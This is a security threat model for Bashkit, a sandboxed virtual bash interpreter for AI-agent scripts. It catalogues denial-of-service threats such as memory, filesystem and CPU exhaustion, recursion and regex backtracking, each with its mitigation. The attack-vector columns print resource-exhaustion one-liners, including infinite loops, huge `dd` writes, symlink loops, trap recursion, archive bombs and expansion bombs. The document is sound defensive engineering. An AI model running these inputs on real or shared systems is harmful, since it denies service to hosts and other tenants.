---
type: Threat Model
title: Threat Model
description: Bashkit assets, trust boundaries, threats, mitigations, and stable threat identifiers.
tags:
  - bashkit
  - security
  - threats
---

# Bashkit Threat Model

## Status

Living document

## Overview

Bashkit is a virtual bash interpreter for multi-tenant environments, primarily designed for AI agent script execution. This document analyzes security threats and mitigations.

**Threat Actors**: Malicious or buggy scripts from untrusted sources (AI agents, users)
**Assets**: Host CPU, memory, filesystem, network, secrets, other tenants

---

## Threat ID Management

This section documents the process for managing stable threat IDs.

### ID Scheme

All threats use a stable ID format: `TM-<CATEGORY>-<NUMBER>`

| Prefix | Category | Description |
|--------|----------|-------------|
| TM-DOS | Denial of Service | Resource exhaustion, infinite loops, CPU/memory attacks |
| TM-ESC | Sandbox Escape | Filesystem escape, process escape, privilege escalation |
| TM-INF | Information Disclosure | Secrets access, host info leakage, data exfiltration |
| TM-INJ | Injection | Command injection, path injection |
| TM-NET | Network Security | DNS manipulation, HTTP attacks, network bypass |
| TM-AVAIL | Availability | Fail-open design choices that keep requests flowing when optional auth/signing steps fail |
| TM-ISO | Isolation | Multi-tenant cross-access |
| TM-INT | Internal Errors | Panic recovery, error message safety, unexpected failures |
| TM-GIT | Git Security | Repository access, identity leak, remote operations |
| TM-LOG | Logging Security | Sensitive data in logs, log injection, log volume attacks |
| TM-CRY | Cryptographic Material Security | Private key handling, zeroization, key lifetime minimization |
| TM-PY | Python Security | Embedded Python sandbox escape, VFS isolation, resource limits |
| TM-TS | TypeScript Security | Embedded TypeScript sandbox escape, VFS isolation, resource limits |
| TM-SQL | SQLite Security | Embedded SQLite sandbox escape, VFS isolation, resource limits |
| TM-MCP | MCP Filesystem Security | MCP server mounts (`mcpfs`): names, limits, credentials, tenant isolation |
| TM-LLM | llm Command Security | Opt-in `llm` command (`contrib/llm`): keys, egress through providers, spending limits |
| TM-SSH | SSH Security | Host allowlist, credential handling, session limits, host key verification |
| TM-FS | Filesystem Mount Security | RealFs mount defaults, sensitive host path exposure |
| TM-SNAP | Snapshot Security | Snapshot integrity, digest forgery |
| TM-UNI | Unicode Security | Byte-boundary panics, invisible chars, homoglyphs, normalization |

### Adding New Threats

1. **Assign ID**: Use next available number in category (e.g., TM-DOS-010)
2. **Never reuse IDs**: Deprecated threats keep their ID with `[DEPRECATED]` prefix
3. **Update public doc**: Add entry to `crates/bashkit/docs/threat-model.md`
4. **Add code comment**: Reference threat ID at mitigation point (see format below)
5. **Add test**: Create test in `tests/integration/threat_model_tests.rs` referencing ID

### Code Comment Format

```rust
// THREAT[TM-XXX-NNN]: Brief description of the threat being mitigated
// Mitigation: What this code does to prevent the attack
```

### Public Documentation

The public-facing threat model lives in `crates/bashkit/docs/threat-model.md` and is
embedded in rustdoc. It contains:
- High-level threat categories
- Attack vectors and mitigations
- Links to relevant code and tests
- Caller responsibilities

---

## Trust Model

```
┌─────────────────────────────────────────────────────────────┐
│                      UNTRUSTED                               │
│  ┌─────────────────────────────────────────────────────┐    │
│  │              Script Input (bash code)                │    │
│  └─────────────────────────────────────────────────────┘    │
│                           │                                  │
│                           ▼                                  │
│  ┌─────────────────────────────────────────────────────┐    │
│  │     TRUST BOUNDARY: Bash::exec(&str)                │    │
│  └─────────────────────────────────────────────────────┘    │
│                           │                                  │
└───────────────────────────┼──────────────────────────────────┘
                            ▼
┌─────────────────────────────────────────────────────────────┐
│                      VIRTUAL                                  │
│  ┌──────────┐  ┌──────────┐  ┌──────────┐  ┌──────────┐    │
│  │  Parser  │→ │Interpreter│→ │Virtual FS│  │ Network  │    │
│  └──────────┘  └──────────┘  └──────────┘  └──────────┘    │
│                                                              │
│  Controls: Resource Limits, FS Isolation, Network Allowlist │
└─────────────────────────────────────────────────────────────┘
```

---

## Threat Analysis by Category

### 1. Resource Exhaustion (DoS)

#### 1.1 Memory Exhaustion

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-DOS-001 | Large script input | `Bash::exec(huge_string)` | `max_input_bytes` limit (10MB) | **MITIGATED** |
| TM-DOS-002 | Output flooding | `yes \| head -n 1000000000` | Command limit stops loop | Mitigated |
| TM-DOS-003 | Variable explosion | `x=$(cat /dev/urandom)`, `dd if=/dev/zero` | A plain whole-file read of /dev/urandom returns a bounded 8KB (/dev/zero 1 MiB); sized and streaming device reads (`head -c`, `od -N`, `cat /dev/zero \| ...`, `tr < /dev/urandom`) are generated on demand up to `DEVICE_READ_MAX` = `DD_MAX_BYTES` and fail with a message past it, never silently short (#3159, `endless_device_limit_tests`); `dd` selects at most `DD_MAX_BYTES` (64 MiB) per copy; checked `conv=sync` padding must also fit that cap before allocation, and copy capacity retains a shared live-memory lease through output handling (`dd` unit tests, `dd_tests`) | Mitigated |
| TM-DOS-004 | Array growth | `arr+=(element)` in loop | Command limit | Mitigated |

**Current Risk**: LOW. Implementation: `ExecutionLimits` in `limits.rs`, `max_input_bytes` 10MB (TM-DOS-001), `max_commands` 10K per `exec()` (TM-DOS-002, TM-DOS-004).

**Scope**: Limits are enforced **per `exec()` call**. Counters reset at the start of
each invocation via `ExecutionCounters::reset_for_execution()`, so a prior script
hitting the limit does not permanently poison the session. The timeout (30s) provides
the wall-clock backstop. Within one invocation, `ExecutionBudget` counters do not reset
at subsystem or descendant boundaries; exhaustion poisons that request. Separate
`SessionLimits` remain the cross-`exec()` backstop.

#### 1.5 Filesystem Exhaustion

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-DOS-005 | Large file creation | `dd if=/dev/zero bs=1G count=100`; `truncate -s 4G /tmp/p` | `max_file_size` limit; builtins that resize VFS file buffers validate target lengths before allocation | **MITIGATED** |
| TM-DOS-006 | Many small files | `for i in $(seq 1 1000000); do touch $i; done` | `max_file_count` limit | **MITIGATED** |
| TM-DOS-007 | Zip bomb | `gunzip bomb.gz` (small file → huge output) | Decompression limit | **MITIGATED** |
| TM-DOS-008 | Tar bomb | Archive extraction exceeds filesystem quotas | Tar preflight checks file count and total bytes against current VFS usage as it scans entries and checks the directory quota before storing each distinct directory path. Successful preflight precedes VFS mutations. | **MITIGATED** |
| TM-DOS-009 | Recursive copy | `cp -r /tmp /tmp/copy` | FS limits | **MITIGATED** |
| TM-DOS-010 | Append flood | `while true; do echo x >> file; done` | FS limits + loop limit | **MITIGATED** |
| TM-DOS-105 | RealFs append memory exhaustion | A tiny append to a large writable host file buffers the full existing file | Add to the file in place, and cut a write that failed off again | **MITIGATED** |
| TM-DOS-148 | RealFs whole-file read memory exhaustion | A whole-file read of a host file allocates before command-level resource admission | Reject opened files above the read ceiling before allocating the read buffer and cap the actual read at the ceiling plus one byte for overflow detection. The ceiling is the host's `FsLimits::max_file_size` (default 10,000,000 bytes; #3305), so raising it for large files raises what one read may hold; scripts cannot change it. Files offered through `open_reader` are read in 64 KiB parts and may be larger than the ceiling: each part is charged to `max_aggregate_input_bytes` before use, and a command that collects its input leases it and stops at `max_file_size` | **MITIGATED** |
| TM-DOS-150 | Embedded runtime VFS read storage | File reads and directory listings materialize host storage while the VM is suspended | Reserve against the remaining runtime memory and shared input and live-byte budgets before allocating, meter the returned value, and require bounded-read support from the backend | **MITIGATED** |
| TM-DOS-113 | Deep Agents direct VFS traversal/result amplification | Dense matching files or broad recursive searches bypass shell execution limits and amplify into host objects | Mandatory grep count (1,000) and matched-byte (100 KB) caps; line scans stream instead of materializing `splitlines()`; every direct walk carries a per-operation deadline, 10,000-file and 10 MB traversal budget, and a cancellation flag the async workers set. Budgets are per-operation by design: nothing is retained once an operation returns, so a session-lifetime counter would only drain and eventually fail a healthy session | **MITIGATED** |
| TM-DOS-034 | TOCTOU in append_file | Concurrent appends between read-lock and write-lock bypass size checks | Single write lock for entire read-check-write | **FIXED** |
| TM-DOS-035 | OverlayFs limit check upper-only | `check_write_limits()` ignores lower layer usage, allowing combined usage to exceed limits | `OverlayFs::check_write_limits` now uses `compute_usage()` (combined upper + lower minus overrides); the upper layer also enforces its configured limits | **MITIGATED** |
| TM-DOS-036 | OverlayFs usage double-count | `compute_usage()` double-counts overwritten/whited-out files | `compute_usage()` subtracts shadowed lower files when the upper layer carries an override or whiteout | **MITIGATED** |
| TM-DOS-037 | OverlayFs chmod CoW bypass | `chmod` copy-on-write writes to unlimited upper layer, bypassing overlay limits | `chmod`'s file/directory CoW path checks `check_write_limits()` and `check_dir_count()` before promoting to upper | **MITIGATED** |
| TM-DOS-038 | OverlayFs incomplete recursive whiteout | `rm -r /dir` only whiteouts directory, not children; lower layer files remain visible | `OverlayFs::remove(recursive=true)` stages a bounded set of lower-layer descendant whiteouts before mutating either layer; `is_whiteout()` also checks ancestor whiteouts | **MITIGATED** |
| TM-DOS-039 | Missing validate_path in VFS methods | `remove`, `stat`, `read_dir`, `copy`, `rename`, `symlink`, `chmod` skip `validate_path()` | All `FileSystem` methods on `InMemoryFs` and `OverlayFs` call `validate_path()`; `MountableFs` validates via the root limits before delegating (TM-DOS-046) | **MITIGATED** |
| TM-DOS-040 | Integer truncation on 32-bit | `u64 as usize` casts in network/Python extension silently truncate on 32-bit, bypassing size checks | All `u64`-to-`usize` size-check casts in `network/client.rs` (Content-Length checks) and `bashkit-python/src/lib.rs` (limits propagation) use `usize::try_from(...).unwrap_or(usize::MAX)` so over-`usize` values fail safe instead of wrapping | **MITIGATED** |
| TM-DOS-160 | Java binding root has no filesystem quotas | A script fills the default in-memory root of `com.everruns:bashkit` until the JVM runs out of heap | The guest's `ZeroRoot` enforces `FsLimits` on every mutation with Bashkit's own checks: the profile's on the default root, only the explicitly set ones on a caller-supplied root. Every path is validated (reads, copy sources, removes), one lock spans each check and its mutation, symlinks are checked at their stored relative target, directory renames validate every moved path, and a snapshot is checked whole before restore (`FsLimitsTest`) | **MITIGATED** |
| TM-DOS-161 | Java JDK transport starts a client per connect timeout | A script varies `--connect-timeout` so the JDK transport builds up to 600 `HttpClient`s, each with its own selector thread | Connect timeouts round down to one of nine buckets, one client each (`NetworkTest.connectTimeoutsShareClients`) | **MITIGATED** |
| TM-DOS-162 | `bc` big-number exhaustion | `9^9^9`, `e(999999)`, `((((...`, or a stored huge number printed or copied many times: exact decimals (#3190) make a tiny script ask for unbounded digits, memory or native stack | `builtins/limits.rs` caps digits per number (100,000, checked before a power or shift is computed), `scale` (1,024), nesting (100), variable bytes and output bytes (10 MB each); base conversions and arithmetic charge the request work budget by the product of its operand sizes first (`bc_bounds_untrusted_input`) | **MITIGATED** |
| TM-DOS-164 | jq evaluator threads | A script starts many `jq -n inputs`, or one that never ends, so that threads pile up or outlive their command | At most 32 per execution, further filters run without one; the thread has the memory meter, budget and deadline of its execution, and ends when its command is dropped: the next request for input fails, and the meter's poll stops a filter that asks for none (`jq_threads_are_bounded`) | **MITIGATED** |
| TM-DOS-165 | Nested extglob groups multiply their text | `@($(@($(…` and mixes of it with `>(`, `!(` and `"`: the group reader rewrote the quotes and marker bytes of a `$(…)` inside it, and the changed text was read again at the next level. A script of 519 bytes took 10 s and 2 GB; `analyze()` and `Parser::new` have no time limit by default. For the same reason `@($(printf '%s' 'a;b'))` ran `b`, and the value of `"$x"` in `@("$x")` was read as a pattern, so `x='*'` matched every word | The reader copies an expansion as written, with the readers that other words use, and marks quoted values. Regression: `nested_extglob_groups_parse_in_time`, `extglob_group_copies_expansions_as_written`, `extglob-group-text.test.sh` | **MITIGATED** |

> **Scope of the FS quotas above (TM-DOS-005/006/010, `max_file_size` /
> `max_file_count` / `max_total_bytes`)**: these are enforced by the
> in-memory and overlay backends. They do **not** apply to a `RealFs` mount
> in `RealFsMode::ReadWrite`, `RealFs::limits()` returns `unlimited()` and
> writes go straight to the host with no byte/count quota. This is by design
> (`--mount-rw` is sandbox-breaking, see TM-ESC-030), but it means a script
> with a writable real-FS mount can exhaust host disk/inodes. Use
> `--mount-ro` for untrusted scripts. The same applies to a JS host
> filesystem in the wasm bindings (`new Bash({ fs })`, TM-FS-017): bytes live
> in the embedder's store, so the embedder owns the quota. The Java binding's
> root enforces `FsLimits` in the guest (TM-DOS-160).

**TM-DOS-034**: Fixed. `InMemoryFs::append_file()` now uses a single write lock for the entire
read-check-write operation, preventing TOCTOU races. See `fs/memory.rs:940-942`.

**TM-DOS-035** (mitigated): `OverlayFs::check_write_limits` now sources its accounting from
`compute_usage()`, which sums combined upper + lower bytes minus overrides. Overlay mutations share
one async mutex from quota admission through publication and lower-layer accounting.
Directory renames hold it across rollback to preserve competing writes. Concurrent
admission is covered by `concurrent_writes_share_combined_quota`. Regression tests:
`tests/threat_model_tests.rs::overlay_limit_accounting::tm_dos_035_combined_byte_limit` and
`…tm_dos_035_combined_file_count_limit`.

**TM-DOS-036** (mitigated): `compute_usage()` deducts a lower file's bytes when the upper
carries an override (overwrite) or whiteout (delete). Regression tests:
`overlay_limit_accounting::tm_dos_036_no_double_count_on_override` and
`…tm_dos_036_whiteout_deducts_usage`.

**TM-DOS-037** (mitigated): The CoW path on `chmod` (file or directory) calls
`check_write_limits()` / `check_dir_count()` before promoting the entry to `self.upper`, so
chmod cannot smuggle bytes or directory entries past the overlay's combined limit. Regression
tests: `overlay_limit_accounting::tm_dos_037_chmod_file_cow_checks_limits`,
`…tm_dos_037_chmod_dir_cow_checks_limits`,
`…tm_dos_037_mkdir_checks_dir_limits`,
`…tm_dos_037_recursive_mkdir_counts_all_new_dirs`.

**TM-DOS-038** (mitigated): `OverlayFs::remove(recursive=true)` preflights a bounded
lower-layer walk and emits a whiteout for each staged descendant; `is_whiteout()` additionally treats any
descendant of a whited-out ancestor as hidden. Regression tests:
`overlay_limit_accounting::tm_dos_038_recursive_delete_hides_all_children` and
`…tm_dos_038_recursive_delete_deducts_all_bytes`.

**TM-DOS-039** (mitigated): Every `FileSystem` method on `InMemoryFs` and `OverlayFs` calls
`validate_path()`; `MountableFs` validates each path against the root layer's limits before
delegation (see TM-DOS-046). Regression tests: `path_validation_security` module
(8 tests) plus the overlay/mountable tests in `security_audit_pocs`.

**TM-DOS-040**: `network/client.rs:236,419` and `bashkit-python/src/lib.rs:197,200` cast `u64` to
`usize`. On 32-bit, `Content-Length: 5GB` truncates to ~1GB. Fix: use `usize::try_from()`.

**Current Risk**: MEDIUM - OverlayFs limit accounting has multiple gaps (TM-DOS-034 to TM-DOS-039)

**Implementation**: `FsLimits` in `fs/limits.rs`, `max_total_bytes` 100MB (TM-DOS-005/008/009), `max_file_size` 10MB (TM-DOS-005/007), `max_file_count` 10K (TM-DOS-006/008).

**Zip Bomb Protection** (TM-DOS-007): decompression checks output size against `max_file_size`; archive extraction checks total against `max_total_bytes` and aborts early.

**Monitoring**: `du` and `df` builtins allow scripts to check usage

#### 1.6 Path and Name Attacks

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-DOS-011 | Symlink loops | `ln -s /a /b; ln -s /b /a` | `FollowFs` follows at most 40 links per lookup (Linux MAXSYMLINKS), then fails with "Too many levels of symbolic links"; `find -L` adds canonical-path loop detection (TM-DOS-121). `grep -R` uses the same resolver and skips resolved ancestor cycles, charges traversal to the shared execution budget, leases pending paths/listings, and admits and scans one file at a time; quiet matches stop traversal. Regressions: `grep_recursive_security_tests` (single/two-link and parent cycles, sibling aliases, traversal work, live file bytes, aggregate input, per-file lease release). Regressions: `fs::follow::tests::loops_fail_with_eloop`, `hop_limit_allows_long_chains`, `symlink_loop_is_reported` spec | **MITIGATED** |
| TM-DOS-012 | Deep directory nesting | `mkdir -p a/b/c/.../z` (1000 levels) | `max_path_depth` limit (100) | **MITIGATED** |
| TM-DOS-013 | Long filenames | Create 10KB filename | `max_filename_length` (255) + `max_path_length` (4096) | **MITIGATED** |
| TM-DOS-014 | Many directory entries | Create 1M files in one dir | `max_file_count` limit | **MITIGATED** |
| TM-DOS-015 | Unicode path attacks | Homoglyph/RTL override chars | `validate_path()` rejects control chars and bidi overrides | **MITIGATED** |

**Current Risk**: LOW. Implementation: `FsLimits` in `fs/limits.rs`, `max_path_depth` 100 (TM-DOS-012), `max_filename_length` 255 + `max_path_length` 4096 (TM-DOS-013); `validate_path()` rejects control chars and bidi overrides (TM-DOS-015).

**Note**: Symlinks are followed only by the session's outermost layer (`fs/follow.rs`); inner
layers never follow. Each lookup is capped at 40 links, so a loop costs at most 40 x path-depth
`lstat` calls before failing with ELOOP (TM-DOS-011).

#### 1.2 Infinite Loops

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-DOS-016 | While true | `while true; do :; done` | Loop limit (10K) | **MITIGATED** |
| TM-DOS-017 | For loop | `for i in $(seq 1 inf); do` | Loop limit | **MITIGATED** |
| TM-DOS-018 | Nested loops | `for i in ...; do for j in ...; done; done` | Per-loop + `max_total_loop_iterations` (1M) | **MITIGATED** |
| TM-DOS-019 | Command loop | `echo 1; echo 2; ...` x 100K | Command limit (10K) | **MITIGATED** |

**Current Risk**: LOW. Implementation: `limits.rs`, `max_loop_iterations` 10K per loop (TM-DOS-016/017), `max_total_loop_iterations` 1M global (TM-DOS-018), `max_commands` 10K per `exec()` (TM-DOS-019).

All counters (commands, loop iterations, total loop iterations, function depth)
reset at the start of each `exec()` call. This ensures limits protect against
runaway scripts without permanently breaking the session.

#### 1.3 Stack Overflow (Recursion)

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-DOS-020 | Function and signal-trap recursion | `f() { f; }; f` or `trap 'kill -USR1 $$' USR1; kill -USR1 $$` | Signal handlers, functions, source, and child shells share the function-depth counter, plus a dedicated trap-nesting cap of 3 that trips first on small stacks; direct, mutual, and mixed signal recursion cannot refresh either. Nested-trap exhaustion is skipped with a diagnostic and the first trip fails the exec as a resource-limit error, while handler logic failures never disturb the interrupted command (TM-DOS-030). The default limit is 16. An embedder may raise it to at most 100 (#3192): since the stack grows on demand (TM-DOS-142), 100 levels are safe on a 2 MiB stack, also when a deadline drops them (`raised_function_depth_is_safe_up_to_the_ceiling`). On wasm the stack cannot grow and 16 stays the ceiling; before stack growth, a default of 100 overflowed it (#2459). CLI subprocess tests run direct, mutual, and mixed signal/function/source recursion on that stack size with small command budgets. | **MITIGATED** |
| TM-DOS-021 | Command sub nesting | `$($($($())))` | Child parsers increment shared AST depth and inherit ceiling, fuel, budget and timeout origin; heap ownership and outlined nonrecursive frames keep the hard cap stack-safe | **MITIGATED** |
| TM-DOS-022 | Parser recursion | Deeply nested `(((())))` | `max_ast_depth` limit (100) + `HARD_MAX_AST_DEPTH` cap (100) | **MITIGATED** |
| TM-DOS-026 | Arithmetic recursion and expansion amplification | `$((((...))))`, `a=a+a; $((a))`, `i=arr[i]; $((arr[i]))`, nested `${a[${a[...]}]}` passed to `let` | `MAX_ARITHMETIC_DEPTH` limit (50) checked before dollar expansion and tokenization; shared fuel across textual expansion, nested read-only subscripts, nameref/key lookup, recursive variable evaluation, and every evaluation that starts while another one runs (`declare -n z='i[z[z]]'; $((z))`), so the budget belongs to the interpreter; generated expression/key bytes capped at 64 KiB before append; `BudgetedString` leases capacity and temporary value copies before allocation; appends charge shared work and check cancellation/deadline; command boundaries propagate poisoned shared budgets as resource-limit errors. Regressions: `arithmetic_resource_tests`, `reference_cycles_in_subscripts_end_in_bounded_child`, `arithmetic_text_cap_and_cancellation_precede_growth` | **MITIGATED** |
| TM-DOS-064 | Heredoc suffix re-injection CPU amplification | Many `: <<E && : <<E ...` heredocs on one logical line repeatedly copy command-line suffixes | `read_heredoc_with_strip_metered` reports re-injected suffix length; parser charges it to `max_parser_operations` fuel | **MITIGATED** |

**Current Risk**: LOW. Implementation: `max_function_depth` 16 with a hard ceiling of 100 (16 on wasm; TM-DOS-020/021) and `max_ast_depth` 100 (TM-DOS-022) in `limits.rs`; child parsers in command/process substitution inherit remaining depth budget + fuel from parent (TM-DOS-021, `parser/mod.rs`); arithmetic evaluator caps recursion at `MAX_ARITHMETIC_DEPTH` 50, shares expansion fuel across dollar expansion and subscript/variable evaluation, bounds variable cycles, and caps generated expression bytes (TM-DOS-026, `interpreter/mod.rs` `MAX_ARITHMETIC_DEPTH` / `MAX_ARITHMETIC_EXPANSION_*`); heredoc rest-of-line re-injection charged to parser fuel (TM-DOS-064).

**History** (TM-DOS-021): Previously marked MITIGATED but child parsers created via
`Parser::new()` used default limits, ignoring parent configuration. Fixed to propagate parent limits. A later regression also reset depth across
simple-command substitutions and retained large nonrecursive temporaries in
recursive debug-build frames. Child parsers now increment the enclosing depth,
preserve the timeout origin, and parse by reference while heap-owned. Outlined
parameter parsing and AST assembly keep the unchanged hard ceiling stack-safe
on default 2 MiB test threads (TM-DOS-044).

#### 1.4 CPU Exhaustion

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-DOS-023 | Long computation | Complex awk/sed regex, including repeated evaluation of dynamic awk and `[[ =~ ]]` operands | Linear-time regex engine; runtime regex compilation cached per evaluator (64 entries / 1 MB retained pattern text, including invalid patterns); conditional searches retain one scratch cache up to 64 KiB, replaced on pattern changes and cleared on compilation misses/execution reset; existing 1 MB engine limits and timeout (30s). A `[[ =~ ]]` pattern over 1 MB is compiled again for ASCII text, or up to 10 MB under a budget lease; one that is still too large ends the run with an error, never as "no match" (#3253) | **MITIGATED** |
| TM-DOS-024 | Parser hang | Malformed input | `parser_timeout` (5s) + `max_parser_operations` | **MITIGATED** |
| TM-DOS-025 | Regex backtrack | `grep "a](*b)*c" file`; `grep -P '(a+)+$' file` | Default `regex` engine is linear-time; `grep -P`, grep BRE/ERE back-references (`\(a\)\1`) and `sed` fancy-regex paths capped by `FANCY_BACKTRACK_LIMIT` (1M steps). Exceeding it is an error (grep and rg exit 2, sed exits 1), not a hang and not "no match" | **MITIGATED** |
| TM-DOS-027 | Builtin parser recursion | Deeply nested awk/jq/expr/test/find/SQL/Python expressions, including unary operator chains after an awk `$` field operator | awk: every recursive grouping, statement, unary expression, and field operand shares `AWK_MAX_PARSER_DEPTH` (100), while operator chains share a 1,000-node tree cap (`builtins/awk/parser.rs`), so parsing and evaluator recursion are bounded; jq: `MAX_JQ_JSON_DEPTH` (100) bounds input, and `meter::MAX_VALUE_DEPTH` (100) bounds generated arrays/objects and `fromjson` before descent (#3013); constructors and arbitrary child attachments reject excessive depth before traversal or recursive destruction. jq programs: `builtins/jq/nesting.rs` limits how deep one nests before it is parsed (2,000 levels, 200 on wasm), since a chain such as `. | . | .` is as deep as it is long, and jq compiles and runs on a 64 MiB stack of its own (`on_evaluator_stack`, native only). `expr`, `test` and `find` had no limit; parentheses and negations nest at most `MAX_OPERAND_DEPTH` (200) levels now, and a chain of `-a`, `-o` or `,` is one node of any length. awk, SQLite and Monty had limits, but reaching them took more than a 2 MiB stack in some builds; they parse and run on the evaluator stack too. `self_reference_tests::deep_programs_end` feeds nested text to every language and format a builtin parses. Regression: `memory_growth_security_tests::jq` and timed Python child regressions cover generated depth, mutation, shared trees, cleanup and recovery, `jq_value_depth_tests` replays the full-scale filters in a supervised 2 MiB-stack child and pins every jq container construction/mutation site for depth review; `awk_field_depth_bounded` supervises inline and VFS `awk -f` routes with CPU, stack, output, and wall limits, plus an address-space limit where supported | **MITIGATED** |
| TM-DOS-028 | Diff algorithm DoS | `diff` on two large unrelated files | LCS matrix capped at 10M cells; falls back to simple line-by-line output | **MITIGATED** |
| TM-DOS-029 | Arithmetic overflow/panic | `$(( 2 ** -1 ))`, `$(( 1 << 64 ))`, `i64::MIN / -1` | `wrapping_*` / saturating ops; `wrapping_neg` for `i64::MIN / -1` and unary negate; `<<`/`>>` clamp shift amount | **MITIGATED** |
| TM-DOS-043 | Arithmetic side-effect overflow/panic | `((x+=1))` or `$((x++))` at the `i64` boundaries | Compound assignment and prefix/postfix increment/decrement use wrapping arithmetic in both evaluator paths | **MITIGATED** |
| TM-DOS-030 | Parser limit bypass or swallowed parser failure in runtime reparses | `eval`, `source`, trap handlers, arithmetic substitutions, parameter operands, and PS4 use bounded parsers. Parser fuel and depth failures are typed resource-limit errors and propagate to the host. Regression tests exercise low and high limits across handlers and nested parses | **FIXED** |
| TM-DOS-031 | Glob/ExtGlob exponential blowup | `+(a\|aa)` against long string causes O(n!) recursion in `glob_match_impl`; a run of plain `*` (consecutive `****…` or separated `*a*b*…`) previously recursed per value position and blew up (a 33-`*` pattern timed out `glob_fuzz`) | Plain `*` now matches via a single backtracking restore point (the classic linear wildcard algorithm), worst case O(value·pattern), no per-position recursion; `glob_match_impl` still carries a recursion-depth cap for extglob nesting and bails on excessive depth, and every recursive glob/extglob step spends from a `MAX_GLOB_STEPS` (100,000) budget shared by one match or one removal/substitution scan, failing the match once spent; a spent budget fails the execution, it is not a "no match" (#3201). Extended patterns on values over 16 bytes, and any pattern on values over 64, compile to a size-capped regex (`interpreter/pattern_regex.rs`) and match in linear time, so the budget now only bounds negated `!(...)` groups and short values. A class such as `[[:lower:]]` has thousands of members when the value is not ASCII, and a compiled regex takes memory for them before its size cap applies, so their number is limited, and the direct search checks the time limit (`character_class_resource_tests`). `[[ == ]]` understands extglob without `shopt` (bash 5.2), so this budget is what bounds it (`test_cond_extglob_backtracking_is_bounded`); aliases that expand to huge brace ranges go through the same parser-budget check (`interpreter/mod.rs:4216`) | **MITIGATED** |
| TM-DOS-145 | DEBUG trap recursive amplification | `trap 'a=1;b=2;...' DEBUG` amplifies N commands to N*M | Suppress DEBUG trap inside trap handlers (`in_trap` guard) | **FIXED** |
| TM-DOS-032 | Tokio runtime exhaustion (Python) | Rapid `execute_sync()` calls each create new tokio runtime, exhausting OS threads | `PyBash` and `BashTool` create one `Arc<Runtime>` per instance in `__new__` via `make_runtime()` and reuse it for every `execute_sync` call; no per-call runtime construction | **MITIGATED** |
| TM-DOS-033 | AWK unbounded loops | `BEGIN { while(1){} }` or deep user-function recursion | Every awk loop form (`while`, `do`, `for`, `for-in`) honours `ExecutionLimits::max_loop_iterations`; user-function recursion is capped at `AWK_MAX_CALL_DEPTH`; both abort the program with a fatal error (TM-DOS-109); 30s timeout backstop | **MITIGATED** |
| TM-DOS-051 | Removed custom YAML parser recursion | The former `yaml` helper recursively parsed attacker-controlled indentation | The helper and parser were removed when `yq` replaced them; TM-DOS-101 covers the production parser boundary | **REMOVED** |
| TM-DOS-052 | Template engine unbounded recursion | `{{#if}}` and `{{#each}}` blocks call `render_template` recursively with no depth limit | `render_template_inner` checks `depth > MAX_TEMPLATE_DEPTH = 100` and returns a `template: maximum nesting depth exceeded` error | **MITIGATED** |
| TM-DOS-053 | Template `{{#each}}` output explosion | `{{#each arr}}` on large JSON array produces O(n * body) output | Bounded by JSON data file size (max_file_size) | **MITIGATED** |
| TM-DOS-054 | `glob --files` inherits ExtGlob blowup | `glob --files "+(a|aa)" /dir` dispatches to `glob_match` with same exponential cost as TM-DOS-031 | Same as TM-DOS-031, `glob_match_impl` recursion-depth cap covers `glob --files` callers | **MITIGATED** |
| TM-DOS-055 | `split` file count amplification | `split -l 1 bigfile` creates one output file per line; bounded by `max_file_count` FS limit | FS limits (TM-DOS-006) | **MITIGATED** |
| TM-DOS-056 | `source` self-recursion stack overflow | Script that sources itself recurses unboundedly | `source` shares the function call-depth counter; self-/mutual recursion hits `max_function_depth` with a clean error, not SIGABRT | **MITIGATED** |
| TM-DOS-057 | `sleep` bypasses execution timeout | `sleep`, `(sleep N)`, `echo x \| sleep N`, `sleep N & wait`, `timeout N sleep N` all ignore `ExecutionLimits::timeout` | `Bash::exec_impl` wraps execution in `time_compat::timeout(limits.timeout, …)` on every target (a per-call `ExecOptions::timeout` is applied as `min` with it, so callers can only tighten the budget); `sleep` and `timeout` accept any duration under a deadline and are capped at 60 s and 300 s without one; native uses tokio and JS-host wasm uses `setTimeout` through `gloo-timers`. An embedder with an executor of its own gives an instance its timer (`BashBuilder::timer`), which every sleep and timeout of that instance then waits on; native and WASI otherwise use tokio's when a tokio runtime is running. Without either (non-JS embedders, native or WASI outside tokio) there is none: its blocking sleep stops at the nearest active deadline (the execution timeout or a nested `timeout`) and does not complete, so the commands after it do not run, and the timeout checks expiry after every interpreter poll, including a ready result. Synchronous wasm CPU work cannot otherwise yield to a host timer, so command, loop, parser-fuel, and memory limits remain its deterministic backstop. Browser regressions: `sleep yields to the host wall clock`, `timeout enforces a host wall-clock deadline`, `options: timeoutMs bounds a pending async builtin`; native unit tests in `time_compat/no_timer.rs` cover the timer-less sleep and timeout, and `tests/integration/supplied_timer_tests.rs` a supplied timer ending a command that never wakes. | **MITIGATED** |
| TM-DOS-058 | Single-builtin unbounded output | `seq 1 1000000` produces 1M lines despite command limit; single builtin call generates unbounded output (see also #648) | `seq` and `awk` stop with an error at `max_seq_lines`, `max_seq_output_bytes` and `max_awk_output_bytes`. `ExecutionLimits::max_stdout_bytes` and `max_stderr_bytes` truncate the output `execute()` returns (defaults set in `ExecutionLimits::new()`), reported in `stdout_truncated`/`stderr_truncated`; see #648. Output still on its way to a redirect, a variable or a nested body's caller is bounded by `max_live_intermediate_bytes` instead, an error when exceeded, never a silently shortened file (#3143). A host-requested `Execution::output_file` tee writes into the VFS instead, bounded by its own byte cap and `FsLimits` (`max_file_size`, `max_total_bytes`), never host memory | **MITIGATED** |
| TM-DOS-059 | Parameter expansion replacement bomb | `${x//a/$(printf 'b%.0s' {1..1000})}` on large `x` amplifies output multiplicatively (10K × 1K = 10MB); `env NAME=VAL cmd` bypassed variable/env limits, and `$_` tracking could brick recovery commands once near `max_total_variable_bytes`; each `&` in a replacement stands for the match, so `${y//*/$r}` multiplies two values | `max_total_variable_bytes` + `max_stdout_bytes` + the expansion result limit, checked while `&` is filled in; `execute_env_plan` enforces `insert_env_checked`/`insert_variable_checked` (and resets/restores variable budgets cleanly); `set_underscore_best_effort` clears `$_` instead of setting `memory_limit_error` so `echo`/`unset` always recover | **MITIGATED** |
